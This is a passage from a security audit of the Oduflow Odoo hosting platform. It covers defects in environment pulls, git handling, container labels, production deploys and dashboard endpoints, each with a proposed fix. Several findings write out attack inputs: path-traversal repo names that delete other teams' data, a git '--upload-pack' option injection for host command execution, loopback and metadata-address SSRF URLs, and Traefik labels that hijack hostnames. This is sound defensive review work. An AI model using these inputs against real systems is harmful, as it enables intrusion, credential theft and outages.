  stack plan reports a conflict ("existing environment is not owned by this
  stack"). `oduflow.auto_install_modules` is gone: the modules are not
  installed on the rebuilt database and scheduled template refreshes stop
  installing them. A stack environment with `sanitize: false` is rebuilt with
  `sanitize=True`. The tool still reports "recreated from its recorded
  configuration".
- **Fix:** read those labels from the old container and pass them as
  `auto_install_modules`, `stack_labels` and `sanitize`; or refuse recreate
  for stack members, as rename does (`:6510-6516`).

### ENV-14 · P2 · `pull_environment` consumes the git diff before steps that can raise, so the next pull reports "Already up to date" with nothing applied

- **Where:** `docker_ops/env_ops.py:5872-5874`, `:5933-5938`, `:5681-5683`,
  `:6160`, `:6108-6113`; `docker_ops/odoo_ops.py:285-287`;
  `src/oduflow/git_analysis.py:47-68`.
- **Trigger:** auto-mode `pull_and_apply` where a step after `pull_repo`
  raises: `ensure_shared_checkout` fails (extra remote unreachable, repo or
  branch missing); the diff contains a `.csv`, `.po` or data `.xml` under a
  top-level directory with no manifest and a non-identifier name such as
  `e2e-tests/data/x.csv` (`_narrow_auto_plan` keeps the name and
  `upgrade_odoo_modules` raises `ValueError` for the whole list); the
  container recreate at `:6160` fails.
- **Impact:** the clone is already at the new HEAD, so the next call finds
  `old_head == new_head`; the real modules in that pull are never upgraded
  and the container is never restarted. A repository author can cause the
  non-identifier case on purpose, on every pull.
- **Fix:** resolve extra-addons checkouts and build the plan before moving
  the main checkout, or persist a "last applied HEAD" marker and diff against
  it (production already rolls code back for this reason,
  `production_ops.py:3383-3402`); drop non-identifier names in
  `_narrow_auto_plan` with a warning.

### ENV-15 · P2 · `switch_branch` validates the `extra_addons` override only in its last step

- **Where:** `docker_ops/env_ops.py:6338-6340`, `:6377-6384`, `:6398-6411`,
  `:6418-6426`, `:6440-6450`; the failure is raised at `:5933`.
- **Impact:** with a mistyped repo name or a branch that the extra repo does
  not have, the label is rewritten, the container is recreated with
  `install_dependencies=False` and the checkout moves; only then does
  `pull_environment` raise. The environment is left on the new branch with no
  Python dependencies restored and no module action applied; every later
  `pull_and_apply` raises the same error because the label is now invalid; a
  corrected re-run finds `old_head == new_head` and applies nothing.
- **Fix:** validate and resolve every override entry right after
  `fetch_branch`, before `update_environment`; make the same-branch recovery
  path pass `reinstall_all_deps` when the container was recreated without
  dependencies.

### ENV-16 · P2 · `update_environment` swallows a failed filestore-overlay remount and starts Odoo on the raw directory; `restart_environment` has no overlay check

- **Where:** `docker_ops/env_ops.py:7025-7043`, `:7139`; `:4849`; contrast
  `:4965-4984` (`start_environment` aborts in this state and documents why).
- **Impact:** when the overlay cannot be mounted (fuse-overlayfs unavailable,
  template filestore generation missing, stale mount; every rename goes
  through this path because relocation unmounts first, `:6646`), the new
  container binds the empty merged directory and the tool reports "updated
  successfully". Attachments return 404, and files Odoo writes there are
  hidden by the next successful remount.
- **Fix:** verify or remount the overlay before `container.stop()` and abort
  on failure; after a rename, create the container but do not start it and
  return an error status; call `ensure_overlay_mounted` in
  `restart_environment`.

### ENV-17 · P3 · The rename failure message says the data is under the old name when it has already moved

- **Where:** `docker_ops/env_ops.py:6672-6675`, `:6982-6991`.
- **Impact:** if a registry move fails (`OSError`, corrupt `ports.json`,
  hostname registry or `activity.json`) after the workspace directory and the
  database were renamed, the `FlowError` tells the operator the database and
  workspace are intact under the old name. They are under the new name and
  the registries are split between both.
- **Fix:** make the registry moves best-effort, or build the message from
  what `_relocate_environment_state` reports.

## Git, extra addons, template import — `git_ops.py`, `git_analysis.py`, `extra_addons.py`, `template_import.py`, `template_generations.py`, `template_sync.py`

All thirteen files of this slice were read in full. Unless an item says
otherwise, status is **Reported**. The slice reviewer's host-git and symlink
findings are recorded as ENV-01 and ENV-02.

### GIT-01 · P0 · Extra-repo names are never validated on the delete, fetch and checkout paths: a team user can delete an arbitrary host directory and mount another team's repository

- **Status:** Verified for the delete path and for the unvalidated path
  joins. `validate_extra_repo_name` is called only at `extra_addons.py:365`,
  `:448`, `:544`, `:973` and `production_ops.py:1709`, `:2332` (the latter
  with the comment "a '..' or absolute-path key must never reach the rmtree
  below"). The cross-team mount (trigger 2) was not executed. Found by two
  reviewers.
- **Where:** `src/oduflow/extra_addons.py:675-710`
  (`_delete_extra_repo_unlocked`), `:337`, `:598-616`, `:846`, `:1571`,
  `:1768-1776` (`ensure_shared_checkout`); callers that pass the raw name:
  `src/oduflow/server.py:861-874` (`delete_extra_repo`), `:877-905`
  (`update_extra_repo`), `:924-937` (`_parse_extra_addons`), `:1335-1382`,
  `:2897`; `docker_ops/env_ops.py:147-157` (`_normalize_extra_addons`
  validates nothing), `:3101-3102`, `:6338-6340`, `:5928-5941`, `:177-193`;
  `src/oduflow/web_ui.py:1054-1067`, `:5236-5250`, `:5359-5403`.
- **Trigger and impact:**
  1. **Delete.** A team MCP user calls
     `delete_extra_repo(name="/srv/oduflow/team_2")` (or `"../../team_2"`).
     `os.path.join(team.shared_repos_dir, name)` resolves outside the team;
     an absolute `name` replaces the base entirely. The existence check
     passes, there is no `.protected` marker, and the consumer check looks
     for `name` as a key in container labels, so it is empty.
     `checkout_root` is built with the same name and resolves to the same
     directory, so `shutil.rmtree(checkout_root)` deletes it: another team's
     whole data directory (workspaces, templates, production filestore,
     credentials), or any directory the server user (root by default) can
     remove. The following `shutil.rmtree(path)` raises `FileNotFoundError`,
     so the caller sees a masked internal error after the damage is done.
  2. **Read another team's code.**
     `switch_branch(env, branch, extra_addons="<path to team B's bare repo>:<branch>")`,
     or the same value in `create_environment`. `ensure_shared_checkout` runs
     `git worktree add` inside team B's repository and the checkout is
     bind-mounted read-only into team A's container, where team A reads team
     B's private addons (uploaded Enterprise, customer modules). It works
     when B's repository is local (`.local` marker, fetch skipped) or its
     fetch succeeds under A's credentials. The label persists and
     `recreate_environment` replays it.
  3. **Run git in an arbitrary directory.** `update_extra_repo(name=<path>)`
     runs `git -C <path> config / ls-remote / fetch`; a bare-repo-shaped
     directory committed into the caller's own workspace supplies its own
     `config`, which can lead to host command execution (not traced end to
     end).
- **Evidence:**
  ```python
  # extra_addons.py:678-680, 705-708
  path = os.path.join(team.shared_repos_dir, name)
  if not os.path.exists(path):
      raise NotFoundError(f"Extra repo '{name}' not found.")
  ...
  checkout_root = os.path.join(team.shared_extra_checkouts_dir, name)
  if os.path.isdir(checkout_root):
      shutil.rmtree(checkout_root)
  shutil.rmtree(path)
  # server.py:872-873
  team = _resolve_team(ctx)
  _delete(settings, team, name)
  ```
- **Fix:** call `validate_extra_repo_name(name)` at the top of every public
  function in `extra_addons.py` that joins a repo name into a path (delete,
  fetch, protect/unprotect, `is_local_repo`, `ensure_shared_checkout`,
  `ensure_branch_revision`, create/remove worktree, `_repo_operation_lock`),
  and in `_parse_extra_addons` and `_normalize_extra_addons`; validate the
  branch with `validate_branch_name`. Scoped tokens cannot reach these tools,
  so the attacker is a team-level user.

### GIT-02 · P2 · The `[backup]` S3 credentials are lent to every team for any prefix of the backup bucket

- **Status:** Reported by two reviewers, medium confidence. Spec 0069
  documents the fallback but does not consider several teams: an owner
  decision.
- **Where:** `src/oduflow/template_import.py:314-323`
  (`_make_source_client`), `:396-487`, `:1121-1258`, `:1261-1410`;
  `src/oduflow/web_ui.py:3211-3253` (`api_s3_browse`).
- **Impact:** a user of any team posts `/api/s3/browse` with the backup
  bucket name and no keys (the name must be known or guessed). The request is
  signed with the operator's global backup credentials: the team lists every
  team's snapshot, manifest, WAL and filestore keys (team ids, production
  names, sizes, timestamps), and can import as a template any raw-layout dump
  or `.zip` that anyone keeps in that bucket. Oduflow's own `{id}.pgdump`
  snapshots are not importable this way.
- **Fix:** restrict the fallback to an operator-declared import prefix per
  team (or to single-team installations) and refuse prefixes under `walg/`,
  `snapshots/` and `filestore/`.

### GIT-03 · P2 · A leftover `previous-filestore` in the staging directory makes every later template sync fail after it has already reloaded the database

- **Status:** Reported, medium confidence.
- **Where:** `src/oduflow/template_import.py:903-912`, `:929`; callers that
  keep staging on failure at `:1229-1246` and `:1492` (used nightly by
  `template_sync.py:458`).
- **Impact:** if the process dies between the filestore swap and
  `shutil.rmtree(staging)` (a window covering the recursive chown, the
  overlay remount of all environments and the size recomputation),
  `import_staging/<template>/previous-filestore` stays. On every later sync
  `reload_template` replaces the template database first, then
  `os.replace(live_fs, previous_fs)` fails with `ENOTEMPTY`: new database,
  old filestore, repeated until someone removes the directory by hand.
- **Fix:** remove any existing `previous-filestore` before the swap (or use a
  unique name per run) and do the swap precheck before the database reload.

### GIT-04 · P2 · Production extra-addons worktrees resolve a bare branch name, so a same-named tag wins over the branch

- **Status:** Reported, medium confidence (git's ref disambiguation order is
  documented; not executed).
- **Where:** `src/oduflow/extra_addons.py:1586-1596`
  (`git worktree add --detach <path> <branch>`), `:1873-1880`
  (`git reset --hard <branch>`); compare `:1661-1672`.
- **Impact:** for an extra repo registered as a legacy all-branches clone
  (which fetched tags) that has both a tag and a branch named `17.0`, git
  resolves to `refs/tags/17.0`. The production worktree is created at, and on
  every update reset to, the tag's commit; updates report no change while the
  branch moves on.
- **Fix:** pass `refs/heads/<branch>` in both commands.

### GIT-05 · P2 · `git diff --name-only` output is parsed without `-z`, so changes to files with non-ASCII names are ignored

- **Where:** `src/oduflow/git_ops.py:751-765`, `:1047-1059`;
  `src/oduflow/extra_addons.py:1725-1747`, `:1895-1902`; consumer
  `src/oduflow/git_analysis.py:250`, `:47-68`.
- **Impact:** with git's default `core.quotePath`, a path such as
  `my_module/data/Übersicht.xml` comes back quoted and escaped. The
  classifier sees extension `.xml"` and module `"my_module`, so the change
  produces no upgrade and `pull_and_apply` reports nothing to do.
- **Fix:** `git diff --name-only -z` and split on NUL (or
  `-c core.quotePath=false`) in all four places.

### GIT-06 · P3 · `git_user` is spliced into the URL authority after the host was validated

- **Where:** `src/oduflow/git_ops.py:547-559` (`inject_credential_user`);
  `src/oduflow/web_ui.py:5206-5226`, `:5157-5203`;
  `src/oduflow/extra_addons.py:164-174`, `:372-380`.
- **Impact:** with `repo_url="http://github.com/a/b.git"` and
  `git_user="127.0.0.1:8069/x?"`, `validate_repo_url` checks `github.com`,
  then the URL becomes `http://127.0.0.1:8069/x?@github.com/a/b.git` and git
  connects to loopback or to the metadata address. A blind request.
- **Fix:** validate `git_user` against a strict username pattern (or
  percent-encode it) and re-run `validate_repo_url` on the final URL.

### GIT-07 · P3 · Inline HTTPS credentials of an extra repo stay in the bare repo config and on the git command line

- **Where:** `src/oduflow/extra_addons.py:372-380`, `:419`, `:198`;
  `src/oduflow/server.py:797-826`; contrast `git_ops.py:273-285`,
  `:339-362`.
- **Impact:** `add_extra_repo(name, repo_url="https://user:TOKEN@host/...")`
  passes the token in the argv of `git ls-remote` and writes it in clear text
  into `shared_repos/<name>/config` with default permissions; git error
  output for that URL is raised without `redact_url_credentials`.
- **Fix:** call `extract_and_store_inline_credentials` in
  `register_extra_repo` and store only the sanitized URL.

### GIT-08 · P3 · `setup_repo_auth` stores percent-encoded credentials undecoded and always under `protocol=https`

- **Status:** Reported, medium confidence.
- **Where:** `src/oduflow/git_ops.py:297-308`, `:311-321`.
- **Impact:** for `https://user%40corp.com:p%2Fss@host/...` the literal
  strings `user%40corp.com` and `p%2Fss` are stored and sent, so
  authentication fails with correct credentials. For `http://` remotes the
  entry is stored for `https` and never matches.
- **Fix:** `urllib.parse.unquote` both fields and use `parsed.scheme`.

### GIT-09 · P3 · The maintenance container of `refresh_environment` carries no managed or team label and leaks if the server dies mid-refresh

- **Status:** Reported, medium confidence.
- **Where:** `src/oduflow/template_generations.py:397-410`, cleanup at
  `:472`, `:561-562`.
- **Impact:** a `sleep infinity` container named `oduflow-sanitize-<token>`,
  holding the environment's variables (database password), network and
  mounts, stays forever; no listing or cleanup can find it.
- **Fix:** add the managed, team and a purpose label, record the name in the
  refresh journal and remove it during journal recovery.

## Services, Odoo operations, image builds — `docker_ops/odoo_ops.py`, `service_ops.py`, `volume_ops.py`, `volume_file_ops.py`, `build_ops.py`, `image_builds.py`, `client.py`, `stats.py`

All fourteen files of this slice were read in full. Unless an item says
otherwise, status is **Reported**. Findings of this reviewer that duplicate
earlier entries are folded into SRV-03, SRV-05, SRV-08, SRV-09, SRV-11,
SRV-13, SRV-14 and ENV-01.

### DOCK-01 · P0 · `traefik.*` labels baked into a tenant-chosen image let a container claim any hostname behind Traefik

- **Status:** Needs confirmation by one test. The Oduflow side is Verified:
  labels are built only from Oduflow's own values
  (`docker_ops/service_ops.py:466-488`, `docker_ops/env_ops.py:2602-2624`),
  Traefik's static configuration has no label filter
  (`docker_ops/system_ops.py:722-729`), and no code inspects image labels.
  That Docker copies image labels into the container's labels and that
  Traefik's Docker provider reads them is documented behaviour, not executed.
  Found independently by two reviewers.
- **Trigger:** `routing.mode = "traefik"`. A team user calls
  `create_service(image=...)`, `create_environment(odoo_image=...)` or
  `update_environment(odoo_image=...)`, or builds an image with
  `start_image_build` from a Dockerfile in the team's repository. The image
  carries, for example,
  ``LABEL traefik.http.routers.steal.rule="Host(`<victim host>`)"``,
  `traefik.http.routers.steal.priority=100000`, `...entrypoints=websecure`,
  `...tls=true`, `...service=steal` and
  `traefik.http.services.steal.loadbalancer.server.port=8080`. Oduflow itself
  adds `traefik.enable=true` to routed containers. No `privileged` or
  `host_mode` is needed.
- **Impact:** Traefik loads the extra router and its explicit priority beats
  the legitimate one. Traffic for another team's environment, a production
  Odoo domain or the dashboard/MCP host is served by the attacker's
  container, with the victim's existing certificate: session cookies,
  Basic-auth passwords and MCP bearer tokens are captured. A TCP router with
  ``HostSNI(`*`)`` takes every HTTPS route down, production included.
  `loadbalancer.server.url` can point at any URL Traefik can reach; with ACME
  enabled, `tls.certresolver` makes the server request certificates for
  arbitrary names.
- **Evidence:**
  ```python
  # service_ops.py:466-470, 482-487
  labels = {
      settings.managed_label: "true",
      settings.team_label: team.team_id,
      "oduflow.service": name,
  ...
  run_kwargs = {"image": image, "name": container_name, "detach": True,
                "labels": labels, ...}
  # system_ops.py:722-727
  "--providers.docker=true",
  "--providers.docker.exposedbydefault=false",
  "--providers.file.directory=/etc/traefik/dynamic",
  ```
  The comment at `service_ops.py:506-509` names this attack for the
  `hostname` argument only.
- **Fix:** generate all routers through the file provider from Oduflow's own
  state; or, at container creation, inspect the image's `Config.Labels`,
  refuse (or override every key of) any `traefik.*` and reserved `oduflow.*`
  label, and start the container from the inspected image id. A
  `--providers.docker.constraints` filter is not enough, because tenant
  containers are legitimately managed.

### DOCK-02 · P1 · Port mode: a service may publish any host port, including one inside another team's range

- **Status:** Verified for the validation (`1 <= port <= 65535`) and the
  publish; the resulting Docker bind conflict was not executed.
- **Where:** `docker_ops/service_ops.py:228-241`, `:589-592`; victim side
  `docker_ops/env_ops.py:239-267`, `:3222-3230`,
  `src/oduflow/port_registry.py:118-136`.
- **Trigger:** `routing.mode = "port"` (the default) with two teams, B owning
  `port_range = [50100, 50200]`. A user of team A calls
  `create_service(name="x", image="nginx", port=50100)`, or takes the stable
  port of one of B's environments while it is stopped (`auto_stop_hours`
  defaults to 48).
- **Impact:** B's next `create_environment` allocates 50100 (allocation looks
  only at B's registry and B's containers) and fails at container start, on
  every retry. A stopped B environment cannot start again, and A's container
  answers at B's environment URL `http://<host>:<port>`, receiving B users'
  logins.
- **Fix:** in port mode, allocate service host ports from the team's own
  `port_range` through `port_registry`, or at least reject ports outside it.

### DOCK-03 · P2 · Service and helper containers run without memory or pids limits

- **Where:** `docker_ops/service_ops.py:482-488`;
  `docker_ops/client.py:101-103`; `docker_ops/volume_file_ops.py:212-220`;
  limits defined at `docker_ops/stats.py:582-600`.
- **Impact:** an unprivileged bridge service that allocates or forks without
  bound, or fills a `tmpfs` set through `runtime`, exhausts host memory or
  pids; other teams' environments, the shared PostgreSQL and production Odoo
  are OOM-killed. Spec 0027 claims "One client can no longer take the machine
  down by memory exhaustion or a fork bomb"; that holds for environment
  containers only.
- **Fix:** apply `default_env_limits()` (or a service profile) in
  `create_service` and the volume helper containers; retrofit running
  services as migration 0004 did for environments.

### DOCK-04 · P2 · `update_service` leaves the service deleted when validation fails after the old container is removed

- **Where:** `docker_ops/service_ops.py:1505-1510` (preflight), `:1589-1618`,
  `:513-524`, `:610-612`.
- **Impact:** in Traefik mode, `update_service("api", hostname="shop")` where
  `shop.<zone>` is already taken: the old container is stopped and removed
  with its anonymous volumes, then `assert_public_hostname_free` raises. The
  tool reports a hostname conflict while the service no longer exists. Same
  when the registry becomes unreachable between the preflight pull and the
  second pull inside `create_service`.
- **Fix:** run the complete admission in the preflight and pass the
  already-pulled image; on failure after removal, recreate from the preset.

### DOCK-05 · P2 · `run_odoo_tests` validates the normalised module list but passes the raw string to Odoo

- **Where:** `docker_ops/odoo_ops.py:151-156`, `:193`.
- **Impact:** `modules="sale, stock"` (accepted by the validation) becomes
  `-u sale, stock`; Odoo gets `-u sale,` plus a stray positional and exits
  with "unrecognized parameters" instead of running the tests.
- **Fix:** build the flag from `",".join(module_list)`, as the install path
  does (`:322`).

### DOCK-06 · P3 · The log level filter is case-sensitive on the caller's side and silently returns nothing

- **Where:** `docker_ops/odoo_ops.py:272`.
- **Impact:** `get_environment_logs(env, level="error")` upper-cases the line
  but not the level, so nothing matches and the empty result reads as "no
  errors".
- **Fix:** upper-case and validate `level` against the documented set.

### DOCK-07 · P3 · `search_in_odoo` passes the pattern to grep without `--`

- **Where:** `docker_ops/odoo_ops.py:1555-1563`; the volume variant has the
  guard (`volume_file_ops.py:267-271`).
- **Impact:** a pattern beginning with `-` is parsed as a grep option; the
  tool reports "No matches".
- **Fix:** insert `"--"` before `pattern`.

## Production hosting — `docker_ops/production_ops.py`, `production_mcp.py`, `production_registry.py`, `production_access.py`, `webhooks.py`, `postgres_migration.py`

All eleven files of this slice were read in full. Unless an item says
otherwise, status is **Reported**. The reviewer's `prod/<name>` finding is
folded into SRV-01 and its webhook finding into WEB-03.

### PROD-01 · P1 · `reconfigure_production` removes the old container before the new image is known to be runnable

- **Status:** Verified (registry update first at `:2450-2451`, a failed pull
  only logged at `:2522-2528`, `container.remove(force=True)` at `:2603`,
  then `_run_odoo_container` at `:2612`).
- **Where:** `docker_ops/production_ops.py:2450-2451`, `:2515-2542`,
  `:2566-2603`, `:2612`, `:1580`; `docker_ops/client.py:192-201`.
- **Trigger:** `reconfigure_production(name, odoo_image="<tag>")` where the
  tag cannot be pulled and is not present locally (typo, private image
  without registry credentials, registry outage), with Oduflow running as
  root on Linux.
- **Impact:** the record is updated first; the pull failure is only a
  warning; the UID lookup fails and falls back to `100:101` (filestore and
  sessions are chowned to it); the old container is stopped and removed;
  `client.containers.run` then raises. The production has no container (an
  outage), the `unhealthy` flag is never written, the record holds the bad
  image, and repeating the call repeats the failure. It also creates the
  workspace-without-container state of SRV-01.
- **Fix:** after the pull attempt, require `client.images.get(new_image)` to
  succeed before the registry update and before stopping anything. Better:
  keep the old container (stopped or renamed aside) until the new one exists
  and put it back on failure, as `:2584-2601` already does for a failed role
  provisioning.

### PROD-02 · P1 · A failed `git fetch` during a deploy restarts a healthy production and records a rollback

- **Status:** Verified (the `except Exception` at `:3393-3402` turns any
  exception into `exit_code = 1`; the rollback block at `:3507-3512` resets
  code, rewrites the conf and restarts).
- **Where:** `docker_ops/production_ops.py:3383-3402`, `:3419`, `:3441`,
  `:3507-3513`, `:3547-3561`, `:3578-3584`; `docker_ops/env_ops.py:5872`;
  `src/oduflow/git_ops.py:724-738`.
- **Trigger:** `update_production` (manual, dashboard or webhook) while
  `pull_repo` cannot fetch: GitHub outage, the 60 s fetch timeout, expired
  credentials, deleted branch.
- **Impact:** the exception skips the "nothing changed" exit and enters the
  rollback block: `_reset_code` to the unchanged head,
  `reapply_prod_odoo_conf`, `container.restart()`. Every failed fetch
  restarts a production whose code did not change and writes a `rolled_back`
  deploy record. If the restart outlasts `health_timeout`, the production is
  flagged UNHEALTHY. The comment at `:3579-3582` states the opposite intent
  ("a transient pull failure ... must not flag a healthy production").
- **Fix:** in the inner `except`, compare the main head and
  `_worktree_heads` with the pre-deploy values; when nothing moved, re-raise
  so the outer handler records an `error` deploy without restarting.

### PROD-03 · P1 · `reconfigure_production` replaces extra-addon worktrees in place under the running container

- **Status:** Verified for the in-place removal (`:2482-2505`); the effect on
  live Odoo workers is Reported, medium confidence.
- **Where:** `docker_ops/production_ops.py:2450-2451`, `:2482-2507`,
  `:2412-2428`; `docker_ops/env_ops.py:5905-5906`;
  `src/oduflow/extra_addons.py:1558-1612`.
- **Trigger:**
  `reconfigure_production(name, extra_addons={"<repo>": "<new branch>"})` on
  a running production where `create_worktree` fails (branch typo, branch not
  pushed yet, fetch error).
- **Impact:** the old worktree directory is deleted while the running
  container still bind-mounts it, then the exception propagates. The live
  production keeps running with an empty addon directory (recycled workers
  cannot import those modules, static files disappear) and the record already
  holds the new branch. Re-running the same call returns "No settings
  changed; the container was left alone." because neither `updates` nor the
  drift expression notices a missing worktree. The main repository is
  protected against exactly this (`:2459-2461`, clone beside the live
  checkout).
- **Fix:** resolve and fetch every requested extra branch before the registry
  update; stage new worktrees beside the live ones and swap them after the
  old container is removed; add "recorded extra worktree missing or on
  another branch" to the drift expression.

### PROD-04 · P2 · `delete_production(drop_database=True)` deletes the workspace and the record when the DROP fails, and reports the database as dropped

- **Status:** Verified.
- **Where:** `docker_ops/production_ops.py:2754-2767`, `:2812-2836`.
- **Impact:** when `DROP DATABASE` fails (cluster stopped or restarting,
  read-only state), the workspace (filestore, credentials, deploy history) is
  removed, the role drop fails, and the registry record is deleted. The
  result says `"database_dropped": True` and `"kept": []`. The database is
  orphaned with no tombstone, so the purge cannot see it and
  `create_production` refuses the name. Spec 0060 requires that a failed drop
  keeps workspace and tombstone.
- **Fix:** call `_destroy_leftovers(..., require_db_drop=True)` (the safe
  mode at `:2823-2824` exists but is not used here); on failure write a
  tombstone and report `database_dropped: False` with the kept items.

### PROD-05 · P2 · `reconfigure_production(repo_url=... / git_user=...)`: a failed clone leaves the record on the new repository and a retry is a no-op

- **Where:** `docker_ops/production_ops.py:2320-2323`, `:2412-2428`,
  `:2450-2473`.
- **Impact:** the record holds the new URL while the checkout's `origin` is
  the old repository. Repeating the call yields no `updates` and no drift
  ("No settings changed"); `recreate=true` does not re-clone either. Deploys
  keep pulling the old origin while info, dashboard and webhook matching use
  the recorded URL: pushes to the old repository stop matching and pushes to
  the new one produce no-op deploys. A stale `repo.new` directory remains.
- **Fix:** add remote drift to the drift check (compare the checkout's
  `origin` with `record["repo_url"]`), as is done for branch drift
  (`:2389-2404`); or stage the clone before writing the record.

### PROD-06 · P2 · A deploy starts a production that was taken offline with `stop_production`

- **Status:** Reported, medium confidence.
- **Where:** `docker_ops/production_ops.py:3349`, `:3432`, `:3512`,
  `:3011-3021`; `src/oduflow/webhooks.py:163`.
- **Impact:** with `auto_update` enabled, a push to the branch (or any
  `update_production`) brings a deliberately stopped production back online:
  every exit of `_update_production` other than "nothing changed" goes
  through `container.restart()`. Because of PROD-02, a push during a fetch
  failure also starts it. `server.py:525-534` states that starting such a
  production is unwanted.
- **Fix:** record the stop as intent in the registry (or check
  `container.status` on entry) and have webhook deploys skip, or update code
  without starting, a stopped production.

### PROD-07 · P3 · The purge sweep clears tombstones from a stale registry snapshot without taking the production lock

- **Where:** `docker_ops/production_ops.py:2883`, `:2900-2906`,
  `:2758-2760`, `:1404-1409`.
- **Impact:** a production soft-deleted while a sweep is still purging
  earlier entries is still in the `registered` snapshot, so its fresh
  tombstone is treated as stale and removed. The kept database and workspace
  are then never purged and the name stays blocked. No data is lost.
- **Fix:** take the production lock and re-read the registry for that name
  before clearing; in `delete_production`, write the tombstone after the
  record is removed.

## Dashboard backend — `src/oduflow/web_ui.py`, `ui_scope.py`, `ui_totp.py`, `env_share.py`

Two reviewers covered lines 1–4000 and 3960–end; both ranges were read in
full. Unless an item says otherwise, status is **Reported**. Findings that
duplicate earlier entries are folded into SRV-01, SRV-02, ENV-01, GIT-02 and
AUTH-02.

### WEB-01 · P0 · Dashboard create-environment passes an unvalidated `repo_url` to `git clone`

- **Status:** Verified for the missing validation
  (`git_ops.validate_repo_url` is called at `server.py:1350` for the MCP
  path and at `web_ui.py:5182`, `:5220`, `:6898`, `:7219` for other routes,
  but not on this route nor inside `env_ops`) and for the argv (no `--`
  before the positionals). Outcome 2 is **Needs confirmation**: the reviewer
  ran one read-only probe (`git ls-remote "--upload-pack=echo MARK >&2; exit
  1 #" /nonexistent/a:b/repo` printed `MARK` on git 2.50.1); the `git clone`
  form was not executed.
- **Where:** `src/oduflow/web_ui.py:2613`, `:2694-2700`;
  `docker_ops/env_ops.py:2985-2988`, `:3053-3059`, `:2102-2105`;
  `src/oduflow/naming.py:46-90` (`validate_env_name` admits `:`).
- **Trigger and impact:**
  1. **Read another team's checkout; SSRF.** A dashboard session of team A
     sends `POST /api/environments/create` with
     `"repo_url": "/srv/oduflow/team_<B>/workspaces/<env>/repo"` (or a
     `file://` URL, or `http://127.0.0.1:…`, `http://169.254.169.254/…`).
     The host runs `git clone` on any repository the server process can read
     and mounts the result into team A's environment. The path is predictable
     (`/srv/oduflow` default, `team_<id>/workspaces/<env>/repo`). The
     loopback and link-local guard that every other repo-URL entry point
     applies is skipped.
  2. **Option injection, host command execution.** With
     `"env_name": "a:b"` and `"repo_url": "--upload-pack=<shell command> #"`
     the argv becomes
     `git clone --branch main --depth 1 '--upload-pack=<cmd> #' '<workspaces>/a:b/repo'`.
     The destination path is the only positional, git takes it as the
     repository (the `:` makes it pass clone's existence pre-check as a URL),
     and the transport runs the supplied program through the shell as the
     Oduflow server user.
- **Evidence:**
  ```python
  # web_ui.py:2613
  repo_url = (body.get("repo_url") or "").strip()
  # env_ops.py:2102-2105
  cmd = ["git", "clone", "--branch", branch]
  if depth > 0:
      cmd += ["--depth", str(depth)]
  cmd += [clone_url, repo_path]
  ```
- **Fix:** call `git_ops.validate_repo_url` inside
  `env_ops.create_environment` for every non-live-mount create, so all
  callers are covered (its `_SCP_SSH_RE` requires an alphanumeric first
  character, which also closes the option form). Insert `--` before
  `clone_url` in `_clone_repo`. Reject `:` in `validate_env_name` (see
  SRV-02).

### WEB-02 · P1 · The Agent Chat relay parks threads of the event loop's default executor; a handful of open chats deadlocks Agent Chat, attachments and agent-session start-up for every team

- **Status:** Verified (`run_in_executor(None, ...)` for the blocking reads
  and the send at `:6742`, `:6749`, `:6799`; the attachment handlers acquire
  the environment lock and then use the same pool at `:4880-4886`).
- **Where:** `src/oduflow/web_ui.py:6735-6801`, `:6432-6468`, `:6651-6685`,
  `:4885`, `:4924`; the comment at `:696-702` describes this exact problem
  for PTYs.
- **Trigger:** `min(32, cpu_count + 4)` Agent Chat WebSockets open at once
  across the server (8 on a 4-core host). Normal use reaches it:
  `static/chat.js` keeps the socket alive when a chat is minimized. A scoped
  share-link visitor can do it on purpose (`agent-acp` is on the scoped
  allowlist; there is no per-session or per-team cap).
- **Impact:** each open chat keeps one default-executor thread blocked in
  `recv()`. Once the pool is full: every chat's outgoing prompt queues
  forever, so no agent gets input; new Agent Chat and Agent CLI sessions hang
  after `accept()`; attachment upload and delete hang while already holding
  the environment lock, so that environment answers `BusyError` to every
  dashboard and MCP operation until some chat closes. `client.api.exec_create`
  and `exec_start` at `:6721-6732` also run on the event loop itself.
- **Fix:** give the ACP relay its own executor (or read the exec socket with
  asyncio streams); never share a pool between parked readers and short
  jobs; move the attachment and set-up calls to `_offload`; cap concurrent
  chats per team and per scoped session.

### WEB-03 · P1 · Unauthenticated endpoints read an unbounded request body into memory

- **Status:** Verified for both handlers. Found by three reviewers (two rate
  it P1, one P2).
- **Where:** `src/oduflow/web_ui.py:7590-7601` (`webhook_github`, public path
  at `:152`, registered only when `[production].enabled`),
  `src/oduflow/webhooks.py:69-91`, `:218-237`; `src/oduflow/web_ui.py:566`
  (`_read_login_credentials` for `POST /login`); contrast the capped reader
  at `:544-559`.
- **Trigger:** any network client posts a very large body (or several in
  parallel) to `/api/webhooks/github` or `/login`.
- **Impact:** `await request.body()` buffers the whole body before any check.
  The single server process, on the host that also runs the PostgreSQL
  clusters, runs out of memory. For the webhook, one HMAC-SHA256 over the
  body per team, `json.loads` and registry reads then run synchronously
  inside the `async def` handler, blocking the event loop for the dashboard
  and MCP.
- **Fix:** reject on `Content-Length` and cap the streamed read (GitHub's
  maximum payload is 25 MB; `_MAX_PUBLIC_FORM_BYTES` for `/login`); reject a
  missing or malformed signature header before reading; run
  `handle_github_event` through `_offload`.

### WEB-04 · P1 · A scoped share session can read other containers' logs through the `container` query parameter

- **Status:** Verified. Found by three reviewers.
- **Where:** `src/oduflow/web_ui.py:2743-2756`;
  `docker_ops/odoo_ops.py:233-244`; `src/oduflow/ui_scope.py:65-74`,
  `:120-141` (the allowlist matches the path only).
- **Trigger:** the holder of a share link for environment `main` requests
  `GET /api/environments/main/logs?container=<prefix><team>-main-staging-odoo`.
  Any same-team container whose name starts with `<prefix><team>-main-`
  passes: environments `main-staging`, `main/staging`. If the shared
  environment is named `prod` (only the `prod-` prefix is reserved), the
  prefix matches every production container of the team; an environment named
  `svc` reaches every service container.
- **Impact:** a session that specs 0055 and 0028 confine to one environment
  reads the Odoo logs of sibling environments, and in the `prod` / `svc`
  cases production or service logs.
- **Evidence:**
  ```python
  # odoo_ops.py:234-237
  # Only allow containers that belong to this environment.
  env_prefix = get_resource_name(env_name, "", settings.prefix, team.team_id)
  if not container_name.startswith(env_prefix):
      raise NotFoundError(
  ```
- **Fix:** replace the prefix test with an exact check: the container must
  carry `branch_label == env_name` and the team label, or its name must be
  one of the fixed resource names of that environment. For scoped sessions,
  drop the `container` parameter.

### WEB-05 · P1 · Port routing mode sends the dashboard session cookie to every environment's Odoo

- **Status:** Verified for the cookie attributes (host-only, `path="/"`,
